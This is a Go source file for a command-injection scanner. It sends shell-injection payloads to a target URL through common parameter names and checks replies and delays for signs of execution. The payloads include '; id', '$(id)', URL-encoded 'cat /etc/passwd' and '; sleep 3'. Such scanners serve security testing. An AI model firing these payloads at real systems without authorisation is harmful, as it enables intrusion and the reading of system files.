package scanner

import (
	"fmt"
	"net/http"
	"strings"
	"time"
)

type CmdInjectResult struct {
	URL      string `json:"url"`
	Param    string `json:"param"`
	Payload  string `json:"payload"`
	Detected bool   `json:"detected"`
	Evidence string `json:"evidence,omitempty"`
	Blind    bool   `json:"blind,omitempty"`
}

var cmdInjectParams = []string{
	"cmd", "command", "exec", "execute", "run", "ping", "traceroute",
	"nslookup", "host", "dig", "whois", "domain", "ip", "hostname",
	"shell", "bash", "sh", "do", "action", "process", "system",
	"code", "lang", "language", "compile", "javac", "gcc",
}

type cmdInjectTest struct {
	payload  string
	evidence string
}

var cmdInjectTests = []cmdInjectTest{
	{"; ping -c 1 127.0.0.1", "ping"},
	{"| ping -n 1 127.0.0.1", "ping"},
	{"&& ping -c 1 127.0.0.1", "ping"},
	{"`ping -c 1 127.0.0.1`", "ping"},
	{"; id", "uid="},
	{"| id", "uid="},
	{"`id`", "uid="},
	{"$(id)", "uid="},
	{"; whoami", ""},
	{"| whoami", ""},
	{"; echo INJECTED", "INJECTED"},
	{"| echo INJECTED", "INJECTED"},
	{"&& echo INJECTED", "INJECTED"},
	{"`echo INJECTED`", "INJECTED"},
	{"$(echo INJECTED)", "INJECTED"},
	{"%3Bcat%20/etc/passwd", "root:x:"},
	{"%7Ccat%20/etc/passwd", "root:x:"},
}

func DetectCmdInjection(target string, timeout int) []CmdInjectResult {
	var results []CmdInjectResult
	client := &http.Client{
		Timeout: time.Duration(timeout) * time.Second,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	seen := make(map[string]bool)

	timeSensitive := []string{
		"; sleep 3",
		"| sleep 3",
		"&& sleep 3",
		"`sleep 3`",
		"$(sleep 3)",
	}

	for _, param := range cmdInjectParams {
		for _, test := range cmdInjectTests {
			key := param + "|" + test.payload
			if seen[key] {
				continue
			}
			seen[key] = true

			testURL := fmt.Sprintf("%s?%s=%s", target, param, test.payload)
			req, err := http.NewRequest("GET", testURL, nil)
			if err != nil {
				continue
			}
			req.Header.Set("User-Agent", "Mozilla/5.0")

			resp, err := client.Do(req)
			if err != nil {
				continue
			}

			body := make([]byte, 4096)
			n, _ := resp.Body.Read(body)
			resp.Body.Close()
			bodyStr := string(body[:n])

			detected := false
			evidence := ""

			if test.evidence != "" && strings.Contains(bodyStr, test.evidence) {
				detected = true
				evidence = fmt.Sprintf("Command output reflected: %s", test.evidence)
			}

			if strings.Contains(bodyStr, "uid=") || strings.Contains(bodyStr, "gid=") ||
				strings.Contains(bodyStr, "root:x:0:0") {
				detected = true
				evidence = "id command output reflected"
			}

			errMsgs := []string{"syntax error", "command not found", "not recognized",
				"output", "stdout", "stderr", "/bin/sh", "/bin/bash"}
			for _, msg := range errMsgs {
				if strings.Contains(strings.ToLower(bodyStr), msg) {
					detected = true
					if evidence == "" {
						evidence = fmt.Sprintf("Shell error/response detected: %s", msg)
					}
				}
			}

			if detected {
				results = append(results, CmdInjectResult{
					URL:      target,
					Param:    param,
					Payload:  test.payload,
					Detected: true,
					Evidence: evidence,
				})
				break
			}
		}

		if len(results) > 0 {
			break
		}
	}

	if len(results) == 0 {
		for _, param := range cmdInjectParams {
			for _, payload := range timeSensitive {
				testURL := fmt.Sprintf("%s?%s=%s", target, param, payload)
				req, _ := http.NewRequest("GET", testURL, nil)
				req.Header.Set("User-Agent", "Mozilla/5.0")

				start := time.Now()
				resp, err := client.Do(req)
				elapsed := time.Since(start)
				if err != nil {
					continue
				}
				resp.Body.Close()

				if elapsed >= 3*time.Second {
					results = append(results, CmdInjectResult{
						URL:      target,
						Param:    param,
						Payload:  payload,
						Detected: true,
						Evidence: fmt.Sprintf("Time-based detection (sleep): %v", elapsed.Round(time.Second)),
						Blind:    true,
					})
					break
				}
			}
			if len(results) > 0 {
				break
			}
		}
	}

	return results
}
